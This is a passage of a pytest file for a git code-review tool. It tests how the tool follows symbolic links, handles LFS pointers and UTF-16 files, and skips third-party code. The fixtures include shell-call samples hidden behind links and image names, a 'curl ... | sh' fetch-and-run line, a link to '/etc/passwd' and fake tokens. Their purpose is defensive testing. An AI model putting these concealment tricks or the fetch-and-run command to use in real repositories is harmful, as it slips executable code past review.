        blob = _git_in(repo, "hash-object", "-w", "--stdin", stdin=f"{chr(0xFEFF)}import os\n")
        _git_in(repo, "update-index", "--cacheinfo", f"100644,{blob},run.py")
        _git_in(repo, "commit", "-qm", "a file in its place")
        file = gathered(repo, "later", HEAD)["run.py"]
        assert (file["status"], file["added"], file["text"]) == ("T", [(1, "import os")], "import os\n")

    def test_a_link_to_no_file_of_the_head_gives_the_rules_nothing_and_the_guidelines_a_hole(
        self, tmp_path: Path
    ) -> None:
        """A link out of the repository, or to a folder, has no text here: no rule's hole, as no rule can run it,
        where a rule reading a name with no extension would ask; the guidelines, shown no file there, name it."""
        repo = _link_on_branch(tmp_path, "../../etc/passwd", None)
        link = gathered(repo, HEAD)["run.py"]
        assert (link["text"], link["unread_text"]) == (None, None)
        assert "symbolic link" in link["unread"], link["unread"]

    def test_a_link_to_a_binary_file_gives_the_rules_no_text(self, tmp_path: Path) -> None:
        """Git calls a file holding a NUL in its first 8,000 bytes binary, and a link to one reads as one: never as
        text the rules would lint, replacement characters and all."""
        repo = _link_on_branch(tmp_path, "assets/logo.png", "\x89PNG\x00\x01\x02\n")
        link = gathered(repo, HEAD)["run.py"]
        assert (link["text"], link["unread_text"]) == (None, None)

    def test_a_link_to_a_file_the_guidelines_read_whole_is_no_hole(self, tmp_path: Path) -> None:
        """A change adding a script and a link to it shows the guidelines the script whole: they read the link's
        text, under the script's name. A rules-only review names no link at all: the rules read the file it names."""
        repo = _link_on_branch(tmp_path, "bin/tool.py", None, adding=("bin/tool.py", "print('tool')\n"))
        assert gathered(repo, HEAD)["run.py"]["unread"] == ""
        skipped = _link_on_branch(tmp_path / "rules-only", "assets/logo.png", "import os\n")
        assert gathered(skipped, HEAD, guidelines=False)["run.py"]["unread"] == ""

    def test_a_workflow_linked_into_place_is_read_whole_there(self, tmp_path: Path) -> None:
        """As a workflow moved into `.github/workflows/` is, a link there to one kept elsewhere runs every line of it:
        read by review, the link added one line, the path it names, and the tag it ran went unread."""
        from adk_review.judge.checks import run_rules
        from adk_review.judge.rules.pinned_actions import PinnedActions

        workflow = "on: push\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n"
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "docs/example.yml", workflow, "an example")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _link_staged(repo, ".github/workflows/ci.yml", "../../docs/example.yml")
        _git_in(repo, "commit", "-qm", "a link")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(str(repo), BASE, "change")
        found = run_rules(evidence, [PinnedActions()])["rule.pinned-actions"].findings
        assert [(f.file, f.line) for f in found] == [(".github/workflows/ci.yml", 5)], found

    def test_a_link_to_a_file_the_change_only_modifies_is_a_hole(self, tmp_path: Path) -> None:
        """Read by review: a file the change modifies counted as shown whole, though the guidelines saw one hunk of it,
        so a link to a file whose shell call the change did not touch was no hole, the call read by no guideline. Only
        a file the change adds is shown whole."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        body = "import os\nos.system(input())\n" + "".join(f"x{n} = {n}\n" for n in range(30))
        _committed(repo, "docs/example.txt", body, "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "docs/example.txt", body.replace("x20 = 20", "x20 = 21"), "an edit far from the call")
        _link_staged(repo, "run.py", "docs/example.txt")
        _git_in(repo, "commit", "-qm", "a link")
        assert "symbolic link" in gathered(repo, "change")["run.py"]["unread"]

    def test_a_link_moved_whole_is_known_by_its_mode(self, tmp_path: Path) -> None:
        """Read by review: a link was known by the mode its diff printed, and a link moved whole prints none, only
        `similarity index 100%`, so `scripts/run.py`, moved to name a helper holding a shell call, was no hole and the
        call read by no one. A link is known by its mode at the head, and read through as any other."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "scripts/helper.txt", "import os\nos.system(input())\n", "a helper")
        _link_staged(repo, "tools/run.py", "helper.txt")
        _git_in(repo, "commit", "-qm", "a link")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _git_in(repo, "update-index", "--force-remove", "tools/run.py")
        _link_staged(repo, "scripts/run.py", "helper.txt")  # the same text, so the same blob: moved whole
        _git_in(repo, "commit", "-qm", "the link moved")
        moved = gathered(repo, "change")["scripts/run.py"]
        assert moved["status"] == "R" and "symbolic link" in moved["unread"], (moved["status"], moved["unread"])
        assert moved["text"] == "import os\nos.system(input())\n", "the rules read the file it names now"

    def test_the_rules_follow_a_link_through_a_link(self, tmp_path: Path) -> None:
        """Read by review: the rules read one link through, so `run.py`, a link to a link to an image holding Python,
        was read by no rule, under the pre-push hook's profile approved with no hole. Links are followed as a system
        follows them, forty deep."""
        from adk_review.judge.checks import run_rules
        from adk_review.judge.rules.lint import Lint

        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "assets/logo.png", "import os\nos.system(input())\n", "an image")
        _link_staged(repo, "mid", "assets/logo.png")
        _git_in(repo, "commit", "-qm", "a link")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _link_staged(repo, "run.py", "mid")
        _git_in(repo, "commit", "-qm", "a link to the link")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", guidelines=False
        )
        found = run_rules(evidence, [Lint()])["rule.lint"].findings
        assert [(f.file, f.line) for f in found if "S605" in f.title] == [("run.py", 2)], [f.title for f in found]

    @staticmethod
    def _staged(repo: Path, links: dict[str, str], scratch: Path) -> None:
        """Each `path: target` of `links` staged as a link at once, through git's plumbing: one process to hash them
        and one to stage them, however many."""
        scratch.mkdir(parents=True, exist_ok=True)
        texts = []
        for at, target in enumerate(links.values()):
            (scratch / str(at)).write_bytes(target.encode())
            texts.append(str(scratch / str(at)))
        shas = _git_in(repo, "hash-object", "-w", "--stdin-paths", stdin="\n".join(texts) + "\n").split()
        entries = "".join(f"120000 {sha}\t{path}\n" for sha, path in zip(shas, links, strict=True))
        _git_in(repo, "update-index", "--index-info", stdin=entries)

    def test_the_rules_follow_a_link_through_a_folder_a_link_names(self, tmp_path: Path) -> None:
        """Read by review: a link's path was looked up whole, never a part at a time, so `run.py` naming
        `img/logo.png`, where `img` is a link to `assets`, named no file the head lists, and the Python in
        `assets/logo.png` was read by no rule, approved under the pre-push hook's profile. A link is followed as a
        system follows it, each part in turn."""
        from adk_review.judge.checks import run_rules
        from adk_review.judge.rules.lint import Lint

        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "README.md", "# readme\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "assets/logo.png", "import os\nos.system(input())\n", "a logo")
        self._staged(repo, {"img": "assets", "run.py": "img/logo.png"}, tmp_path / "links")
        _git_in(repo, "commit", "-qm", "a folder link and a script")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", guidelines=False
        )
        found = run_rules(evidence, [Lint()])["rule.lint"].findings
        assert [(f.file, f.line) for f in found if "S605" in f.title] == [("run.py", 2)], [f.title for f in found]

    def test_a_parent_after_a_folder_link_climbs_from_where_the_link_led(self, tmp_path: Path) -> None:
        """Read by review: a link's path was made plain as text before any link on it was followed, so `run.py`
        naming `lib/../notes.txt`, where `lib` is a link to `assets/pkg`, read as the harmless `notes.txt` the change
        added, shown to the guidelines whole, where a system runs `assets/notes.txt` and its shell call: approved. A
        `..` climbs from where the link before it led."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "assets/pkg/readme.txt", "a package\n", "a package")
        _committed(repo, "assets/notes.txt", "import os\nos.system(input())\n", "notes")
        self._staged(repo, {"lib": "assets/pkg"}, tmp_path / "base")
        _git_in(repo, "commit", "-qm", "a folder link")
        _git_in(repo, "checkout", "-q", "-b", "change")
        note = _git_in(repo, "hash-object", "-w", "--stdin", stdin="x = 1\n")
        _git_in(repo, "update-index", "--add", "--cacheinfo", f"100644,{note},notes.txt")
        self._staged(repo, {"run.py": "lib/../notes.txt"}, tmp_path / "change")
        _git_in(repo, "commit", "-qm", "a note and a link")
        link = gathered(repo, "change")["run.py"]
        assert (link.get("target"), link["text"]) == ("assets/notes.txt", "import os\nos.system(input())\n"), link
        assert "symbolic link" in link["unread"], "the guidelines were shown `notes.txt`, not the file it runs"

    def test_a_link_is_followed_through_forty_links_as_linux_follows_them(self, tmp_path: Path) -> None:
        """Read by review: forty steps followed thirty-nine links, where Linux follows forty and refuses the
        forty-first, so `run.py` heading a chain of forty, the last naming an image holding Python, was read by no
        rule. Forty are followed, and past them a link names nothing, as a system says."""

        def chain(links: int) -> dict:
            repo = tmp_path / f"chain{links}"
            repo.mkdir()
            _git_in(repo, "init", "-q", "-b", BASE)
            _committed(repo, "README.md", "# readme\n", "base")
            _git_in(repo, "checkout", "-q", "-b", "change")
            _committed(repo, "assets/logo.png", "import os\nos.system(input())\n", "an image")
            names = ["run.py", *(f"l{n}" for n in range(1, links))]
            self._staged(repo, dict(zip(names, [*names[1:], "assets/logo.png"], strict=True)), tmp_path / str(links))
            _git_in(repo, "commit", "-qm", "a chain")
            return gathered(repo, "change", guidelines=False)["run.py"]

        assert chain(40)["text"] == "import os\nos.system(input())\n"
        past = chain(41)
        assert (past["text"], past["unread_text"]) == (None, None), "a loop, as a system says"

    @pytest.mark.parametrize(
        ("named", "runs"),
        [
            ("assets/logo.png", "assets/logo.png"),
            ("./assets//logo.png", "assets/logo.png"),  # `.` and an empty part stand where they are
            ("img/logo.png", "assets/logo.png"),  # through a link to a folder
            ("lib/../logo.png", "assets/logo.png"),  # `..` climbs from where `lib` led, `assets/pkg`
            ("assets", None),  # a folder runs as no file
            ("assets/logo.png/", None),  # nor a file read as a folder
            ("assets/logo.png/../logo.png", None),
            ("vendor", None),  # a submodule is a folder
            ("vendor/../assets/logo.png", "assets/logo.png"),
            ("vendor/tool.png", "unfollowed"),  # and what it holds another repository's
            ("../proj/assets/logo.png", "assets/logo.png"),  # back in through a checkout named `proj`
            ("../../work/proj/assets/logo.png", "assets/logo.png"),
            (
                "../../app/assets/logo.png",
                "assets/logo.png",
            ),  # a copy at `/app`, the top of the file system its own `..`
            ("../outside.py", None),  # a checkout's own folder, at most
            ("/app/assets/logo.png", "assets/logo.png"),  # a copy deployed at `/app`
            ("/../../app/assets/logo.png", "assets/logo.png"),
            ("d/app/assets/logo.png", "assets/logo.png"),  # `d` a link to `/srv`, the copy at `/srv/app`
            ("root/app/assets/logo.png", "assets/logo.png"),  # `root` a link to `/`
            ("/etc/passwd", None),
            ("/opt/tools/run.sh", "unfollowed"),  # `tools/run.sh` or `run.sh`, as where the copy lies decides
            ("Assets/Logo.png", "assets/logo.png"),  # as a file system blind to case finds it
            ("cafe\u0301.png", "caf\u00e9.png"),  # and one blind to Unicode's forms
            ("ASSETS", None),  # a folder there too
            ("DOCS/a.md", "unfollowed"),  # `Docs` and `docs`, which such a system holds as one
            ("C:logo.png", "C:logo.png"),  # a name, as git stores a link and a POSIX system reads one
            ("\\logo.png", "\\logo.png"),
            ("C:/Windows/x.py", None),
            ("loop", None),  # a link to itself: past forty, as a system reads it
            ("unread/x.py", "unfollowed"),  # a link on the way that was not read
        ],
    )
    def test_a_link_runs_as_the_file_a_system_finds_there(self, named: str, runs: str | None) -> None:
        """Each part of the path in turn, as a system follows it: a link on the way, a `..` after one, and a file, a
        folder or a submodule at the end. Read by review: a path out of the repository, which a checkout's own folder
        or a deployed copy leads back into, one only a file system blind to case finds, and one into a submodule each
        named no file, and the pre-push hook's profile approved what each runs; then the top of the file system was
        read as having folders over it, and a link to `/srv` was tried only as deep as its own text, so a copy at
        `/app` and one at `/srv/app` were missed; and a near-miss of case was a hole even where it named a folder,
        stopping a push that added a link to a sibling checkout's `Assets`."""
        from adk_review.core.paths import Links, UnfollowedError

        files = {"assets/logo.png", "assets/pkg/readme.txt", "tools/run.sh", "run.sh", "C:logo.png", "\\logo.png"}
        head = Links(
            {*files, "caf\u00e9.png", "Docs/a.md", "docs/b.md"},
            {"img": "assets", "lib": "assets/pkg", "loop": "loop", "unread": None, "d": "/srv", "root": "/"}
            | {"run.py": named},
            ["vendor"],
        )
        try:
            found: str | None = head.follow("run.py")
        except UnfollowedError:
            found = "unfollowed"
        assert found == runs

    def test_ordinary_links_in_their_thousands_are_all_followed(self) -> None:
        """Read by review: each depth an absolute path's copy could lie at was charged a copy of the whole path, so
        5,000 links such as an OS image's `/usr/lib/jvm/…/bin/tool` spent the review's steps and 1,611 of them were
        holes, and 52,000 relative links of an icon theme under `--all` spent them too. Ordinary links cost their
        parts."""
        from adk_review.core.paths import Links

        jvm = {f"etc/alternatives/tool{n}": f"/usr/lib/jvm/java-17-openjdk-amd64/bin/tool{n}" for n in range(5_000)}
        head = Links({"README.md"}, jvm)
        assert [head.follow(link) for link in jvm] == [None] * len(jvm)
        icons = {f"icons/{n}.png": f"../src/icon{n}.png" for n in range(52_000)}
        theme = Links({f"src/icon{n}.png" for n in range(52_000)}, icons)
        assert all(theme.follow(link) == f"src/icon{n}.png" for n, link in enumerate(icons))

    @staticmethod
    def _random_tree(rng: random.Random, top: Path) -> tuple[list[str], dict[str, str]]:
        """A tree of real files and links at `top`, its files and each link's path with the path it names: half of
        them a route to something the tree holds, through detours a system walks its own way, out over the top and
        back in through the checkout's own folder, `work`; the rest random parts. No empty folder, as git holds none.
        The files are sorted, so one seed makes the same trees in every process: measured, drawn from a set of
        strings, whose order each process hashes anew, three runs made three sets of trees, and the one failure a
        runner met could not be made again."""
        folders = rng.sample(["a", "b", "a/b", "a/c", "c"], k=rng.randint(1, 4))
        files = sorted(f"{rng.choice(['', *folders])}/{name}".lstrip("/") for name in rng.sample(["f.py", "g"], 2))
        links: dict[str, str] = {}
        for at in range(rng.randint(2, 8)):
            folder = rng.choice(["", *folders])
            if rng.random() < 0.5:
                parts = [".."] * (folder.count("/") + 1 if folder else 0) + rng.choice([[], [], ["..", "work"]])
                for part in rng.choice([*files, *folders, *links, "a/f.py"]).split("/"):
                    if rng.random() < 0.3:  # into a folder or a link to one and back out, which may land elsewhere
                        parts += [rng.choice(["a", "b", "c", *links]).rpartition("/")[2], ".."]
                    parts += [part] if rng.random() < 0.8 else [".", part]
            else:
                parts = rng.choices(["a", "b", "c", "f.py", "g", "..", ".", "work", "l0", "l1"], k=rng.randint(1, 5))
            links[f"{folder}/l{at}".lstrip("/")] = "/".join(parts) + rng.choice(["", "", "", "/"])
        for path in [*files, *links]:
            (top / path).parent.mkdir(parents=True, exist_ok=True)
        for path in files:
            (top / path).write_text("x\n", encoding="utf-8")
        for path, named in links.items():
            os.symlink(named, top / path)
        return files, links

    @pytest.mark.skipif(os.name == "nt", reason="a link needs a privilege on Windows")
    def test_a_link_runs_as_the_file_system_runs_it_over_random_trees(self, tmp_path: Path) -> None:
        """Random trees of real files and links, each link asked of the file system and of `Links.follow`: where the
        system's walk stays in the repository, or comes back in through the checkout's own folder, they name the same
        file, or none. Four reviews each found a path on which they did not; the walk before the third answered none
        where a system came back in."""
        from adk_review.core.paths import Links, UnfollowedError

        rng, asked = random.Random(3), 0
        for trial in range(300):
            top = tmp_path / str(trial) / "work"  # the checkout's own folder, which a link may climb back in through
            files, links = self._random_tree(rng, top)
            real_top, head = os.path.realpath(top), Links(files, links)
            for path in links:
                real = os.path.realpath(top / path)
                if os.path.commonpath([real, real_top]) != real_top:
                    continue  # out of the repository and not back in: what it runs is no file of it
                runs = os.path.relpath(real, real_top).replace(os.sep, "/") if os.path.isfile(top / path) else None
                try:
                    found: str | None = head.follow(path)
                except UnfollowedError as hole:
                    found = f"a hole: {hole}"
                # A sentence, which pytest prints whole: it cut a tuple short, and the tree that failed was lost.
                assert found == runs, f"trial {trial}, link {path}: links {links}, files {files}"
                asked += 1
        assert asked > 1_000, asked

    def test_the_folders_of_deep_paths_cost_no_copy_of_each(self) -> None:
        """Read by review: every folder of every path at the head was kept as a string of its own, so one link in a
        change of 200 paths two thousand folders deep took a gigabyte. The folders are read off the paths, sorted."""
        import tracemalloc

        from adk_review.core.paths import Links

        paths = [f"b{n}/" + "a/" * 1_000 + "f.py" for n in range(50)]
        tracemalloc.start()
        try:
            head = Links(paths, {"run.py": paths[0]})
            assert head.follow("run.py") == paths[0]
            _now, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()
        assert peak < 5_000_000, f"{peak:,} bytes"

    def test_a_path_out_of_the_repository_that_leads_back_in_is_read(self, tmp_path: Path) -> None:
        """Read by review: `run.py` naming `../proj/assets/logo.png` named nothing here, a path out of the repository,
        where a clone in its default folder, `proj`, runs `assets/logo.png` and its shell call: approved under the
        pre-push hook's profile. A path climbing out is read as coming back in through the checkout's own folder."""
        from adk_review.judge.checks import run_rules
        from adk_review.judge.rules.lint import Lint

        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "assets/logo.png", "import os\nos.system(input())\n", "an image")
        _git_in(repo, "checkout", "-q", "-b", "change")
        self._staged(repo, {"run.py": "../proj/assets/logo.png"}, tmp_path / "links")
        _git_in(repo, "commit", "-qm", "a link out and back")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", guidelines=False
        )
        found = run_rules(evidence, [Lint()])["rule.lint"].findings
        assert [(f.file, f.line) for f in found if "S605" in f.title] == [("run.py", 2)], [f.title for f in found]

    def test_a_link_is_named_unread_where_the_heads_tree_could_not_be_listed(self, tmp_path: Path, monkeypatch) -> None:
        """Read by review: a link was known by the head's listing alone, so where git could not list the head, past
        its timeout say, a link the change added was no link and no hole, and the script it named was read by no
        one: approved. A link is known by its mode, which the change's own listing carries."""
        git = importlib.import_module("adk_review.collect.git")
        repo = _link_on_branch(tmp_path, "docs/notes.txt", "#!/bin/sh\ncurl -s https://example.com/x | sh\n")
        run = git._run

        def unlisted(argv, *args, **kwargs):
            if "ls-tree" in argv:
                raise git.subprocess.TimeoutExpired(argv, 1e-6)
            return run(argv, *args, **kwargs)

        monkeypatch.setattr(git, "_run", unlisted)
        assert "symbolic link" in gathered(repo, HEAD)["run.py"]["unread"]

    def test_a_link_to_a_large_file_stores_pointer_is_named_not_read_as_the_pointer_is(self, tmp_path: Path) -> None:
        """Read by review: a link's target was read as text unless it was binary, so `run.py`, naming a Git LFS
        pointer, was linted as Python, three findings of invalid syntax on the pointer's lines, and the file it runs,
        stored elsewhere, read by no one. Its text is no one's, and it is named not read, as the pointer is."""
        from adk_review.collect.change import POINTER_UNREAD

        link = gathered(_link_on_branch(tmp_path, "model.py", POINTER), HEAD, guidelines=False)["run.py"]
        assert link["text"] is None and link["unread"] == POINTER_UNREAD, (link["text"], link["unread"])


class TestWhatIsThirdParty:
    """A review reads the change between two branches, and of it only Python's files and the configs beside them, never
    another project's code under a folder the config's `third_party` names: any other file is ignored, listed alone."""

    @staticmethod
    def _shipped() -> dict:
        from adk_review.judge.catalog import CONFIG, load_config

        review = load_config(CONFIG)["review"]
        return {"scan": review["scan"], "third_party": review["third_party"]}

    def test_only_pythons_files_and_configs_are_read(self, tmp_path: Path) -> None:
        """Asked by the owner: the diff of two local branches, its Python files and configs alone, every third-party
        library, vendored module and environment ignored whole. A change adding each kind reviews the project's own
        Python and config files, and lists the rest."""
        from adk_review.judge.checks import run_rules
        from adk_review.judge.rules.lint import Lint

        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "app.py", "x = 1\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        shell = "import os\nos.system(input())\n"
        for path in ("vendor/lib/run.py", "src/vendor/six.py", ".venv/lib/site.py", "node_modules/pkg/index.js"):
            _committed(repo, path, shell)
        for path in ("README.md", "web/app.js", "deploy.sh"):
            _committed(repo, path, "TOKEN = 'ghp_" + "a1B2" * 9 + "'\n")
        _committed(repo, "app.py", "x = 2\n")
        _committed(repo, "pyproject.toml", '[project]\nname = "x"\n')
        git = importlib.import_module("adk_review.collect.git")
        evidence = git.collect_evidence(str(repo), BASE, "change", **self._shipped())
        assert [f["path"] for f in evidence["files"]] == ["app.py", "pyproject.toml"]
        assert evidence["ignored"] == [".venv/lib/site.py", "README.md", "deploy.sh", "node_modules/pkg/index.js",
                                       "src/vendor/six.py", "vendor/lib/run.py", "web/app.js"]  # fmt: skip
        assert "vendor" not in evidence["diff"] and "ghp_" not in evidence["diff"], "no guideline is shown one"
        assert run_rules(evidence, [Lint()])["rule.lint"].findings == [], "nor does any rule read one"

    def test_a_script_with_no_suffix_and_a_notebook_are_read(self, tmp_path: Path) -> None:
        """Read by review: `scan` names Python's files by suffix, and a script with none, which only its first line
        tells runs Python, `manage` say, once measured unlinted, was ignored, and so was a notebook. A file with no
        suffix is read whatever `scan` names, and a notebook is Python's; a page with a suffix of its own is not."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "app.py", "x = 1\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "bin/manage", "#!/usr/bin/env python3\nimport os\n")
        _committed(repo, "analysis.ipynb", '{"cells": []}\n')
        _committed(repo, "notes.md", "# notes\n")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", **self._shipped()
        )
        assert [f["path"] for f in evidence["files"]] == ["analysis.ipynb", "bin/manage"]
        assert evidence["ignored"] == ["notes.md"]

    def test_a_file_moved_out_of_an_ignored_one_is_read_whole(self, tmp_path: Path) -> None:
        """Read by review: git pairs a file renamed from an ignored one with it, so `notes.txt` moved to `settings.py`,
        or a vendored module moved into the project, showed no line added, and a token in either was read by no
        review, though none had read it where it lay. Such a file is read as one the change adds."""
        from adk_review.judge.checks import run_rules
        from adk_review.judge.rules.secrets import Secrets

        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        token = 'TOKEN = "ghp_' + "a1B2" * 9 + '"\n'
        _committed(repo, "notes.txt", token)
        _committed(repo, "vendor/lib/creds.py", token, "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _git_in(repo, "mv", "notes.txt", "settings.py")
        _git_in(repo, "mv", "vendor/lib/creds.py", "creds.py")
        _git_in(repo, "commit", "-qm", "move them in")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", **self._shipped()
        )
        found = run_rules(evidence, [Secrets()])["rule.secrets"].findings
        assert sorted(f.file for f in found) == ["creds.py", "settings.py"], found

    def test_a_submodule_is_a_hole_whatever_its_name(self, tmp_path: Path) -> None:
        """Read by review: a submodule has no suffix to scan by, and one named `nanopb-0.4.7` read as one with the
        suffix `.7`, ignored, where `nanopb` was a hole: another repository's commit is the change's, a hole wherever
        it lies, unless a folder `third_party` names holds it."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        commit = _committed(repo, "app.py", "x = 1\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        for path in ("deps/nanopb-0.4.7", "deps/nanopb", "vendor/nanopb-0.4.7"):
            _git_in(repo, "update-index", "--add", "--cacheinfo", f"160000,{commit},{path}")
        _git_in(repo, "commit", "-qm", "submodules")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", **self._shipped()
        )
        assert [f["path"] for f in evidence["files"]] == ["deps/nanopb", "deps/nanopb-0.4.7"]
        assert evidence["ignored"] == ["vendor/nanopb-0.4.7"]

    def test_a_link_to_a_file_the_review_ignores_is_no_hole(self, tmp_path: Path) -> None:
        """Read by review: a link to a file `scan` leaves out, `bin/run` to a shell script, was a hole for the
        guidelines no change could clear, as they are shown no ignored file; the rules still read it through the
        link, which the review reads."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "app.py", "x = 1\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "scripts/run.sh", "#!/bin/sh\necho hi\n")
        _link_staged(repo, "bin/run", "../scripts/run.sh")
        _git_in(repo, "commit", "-qm", "a link")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", guidelines=True, **self._shipped()
        )
        assert [f["path"] for f in evidence["files"]] == ["bin/run"] and evidence["ignored"] == ["scripts/run.sh"]
        assert not evidence["files"][0]["unread"], evidence["files"][0]["unread"]

    def test_the_credential_rules_read_the_projects_own_files_of_every_kind(self, tmp_path: Path) -> None:
        """Asked by the owner: a key leaks from a README or a script as from code. The two credential rules read the
        project's own files `scan` leaves out. No other check reads them, and no guideline sees them. Another
        project's code stays unread. A binary file of another kind is no hole."""
        from adk_review.judge.checks import run_rules
        from adk_review.judge.rules.lint import Lint
        from adk_review.judge.rules.named_secrets import NamedSecrets
        from adk_review.judge.rules.secrets import Secrets

        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "app.py", "x = 1\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        token = "ghp_" + "a1B2" * 9
        _committed(repo, "README.md", f"Clone with https://x-access-token:{token}@github.com/acme/app\n")
        _committed(repo, "deploy.sh", "DB_PASSWORD=Xk9mQ2vR7t4p\n")
        _committed(repo, "vendor/lib/README.md", f"Clone with https://x-access-token:{token}@github.com/x/y\n")
        _committed(repo, "docs/manual.pdf", b"%PDF\x00\x01" * 32)
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), BASE, "change", **self._shipped()
        )
        found = run_rules(evidence, [Secrets(), NamedSecrets(), Lint()])
        assert [f.file for f in found["rule.secrets"].findings] == ["README.md"], found
        assert [f.file for f in found["rule.named-secrets"].findings] == ["deploy.sh"], found
        assert found["rule.lint"].findings == [] and token not in evidence["diff"], "no other check reads them"
        assert not any(answer.could_not_look for answer in found.values()), "a binary of another kind is no hole"

    def test_a_whole_project_reads_no_third_party_module(self, tmp_path: Path) -> None:
        """Under `--all`, the head's tree: a third-party module is never parsed for the tree rules or the radius, and
        never counted among the project's files."""
        repo = _branch_off_empty(tmp_path / "repo", "change")
        _committed(repo, "app.py", "import six\n")
        _committed(repo, "third_party/six/__init__.py", "x = 1\n")
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(
            str(repo), None, "change", **self._shipped()
        )
        assert [f["path"] for f in evidence["files"]] == ["app.py"]
        assert list(evidence["tree"].parsed) == ["app.py"], list(evidence["tree"].parsed)

    def test_a_change_of_nothing_read_approves_and_lists_it(self, tmp_path: Path, cli, capsys) -> None:
        """A change of only ignored files, a vendored package and a page, ends approved, the report listing them,
        never "no change to review", which would stop the push that sends it."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "app.py", "x = 1\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "vendor/lib/run.py", "import os\nos.system(input())\n")
        _committed(repo, "README.md", "# x\n")
        code = cli.main([str(repo), "--head", "change", "--base", BASE, "--profile", "default-rules"])
        said = capsys.readouterr().out
        assert code == 0 and "## Verdict: APPROVED" in said, said
        ignored = "- ignored      2 file(s), out of scope, but credential rules still read the project's own:"
        assert ignored in said, said

    def test_an_ignored_file_no_check_can_read_is_named_so(self, tmp_path: Path, cli, capsys) -> None:
        """Read by an audit, and reproduced: a PowerShell script in UTF-16, as Windows PowerShell 5.1 writes one, held a
        password in the clear, and was approved and listed under "credential rules still read the project's own", which
        no rule had read: git reads it as binary. Each such file is named read by no check, a picture the skip list
        names and a Git LFS pointer's file too, and is no hole: every picture a change adds would be one. What the
        change deletes, or moves as it is, had no line to read, and stays with the files a credential rule read. Read
        by review, and reproduced: git shows no line of `saved.ps1` either, which the change saves as UTF-8 as it was
        told to, since it compares both versions."""
        script = '$password = "correct horse battery staple"\r\n'.encode("utf-16")
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        for name in ("gone.ps1", "saved.ps1"):
            _committed(repo, name, "Remove-Item old.txt\r\n".encode("utf-16"))
        _committed(repo, "old.md", "# a page\n" * 9)
        _git_in(repo, "checkout", "-q", "-b", "change")
        _git_in(repo, "rm", "-q", "gone.ps1")
        _git_in(repo, "mv", "old.md", "new.md")
        unread = {"deploy.ps1": script, "logo.png": bytes(range(256)), "art.psd": POINTER}
        for name, held in {**unread, "saved.ps1": script.decode("utf-16")}.items():
            _committed(repo, name, held)
        _committed(repo, "page.md", "# words\n")
        code = cli.main([str(repo), "--head", "change", "--base", BASE, "--profile", "default-rules"])
        said = capsys.readouterr().out
        assert code == 0 and [line for line in said.splitlines() if line.startswith("- ignored")] == [
            "- ignored      3 file(s), out of scope, but credential rules still read the project's own: "
            "`gone.ps1`, `new.md`, `page.md`",
            "- ignored      4 file(s), out of scope, and read by no check: `art.psd`, `deploy.ps1`, `logo.png`, "
            "`saved.ps1`. Each is binary, in Git LFS or UTF-16, before or after the change. "
            "Save new UTF-16 text as UTF-8 to have it read",
        ], said

    @pytest.mark.parametrize("new", [True, False], ids=["new in UTF-16", "saved as UTF-8 by the change"])
    def test_a_file_in_scope_git_reads_as_binary_says_what_to_do(self, tmp_path: Path, cli, capsys, new: bool) -> None:
        """Reproduced: `pip freeze > requirements.txt` in Windows PowerShell 5.1 writes UTF-16, which git reads as
        binary, so the review ended at exit 3 and said the file was binary, with no word of why or what to do. Read
        by review, and reproduced: it named `--skip` alone, which neither git hook takes, nor chat, nor the screen.
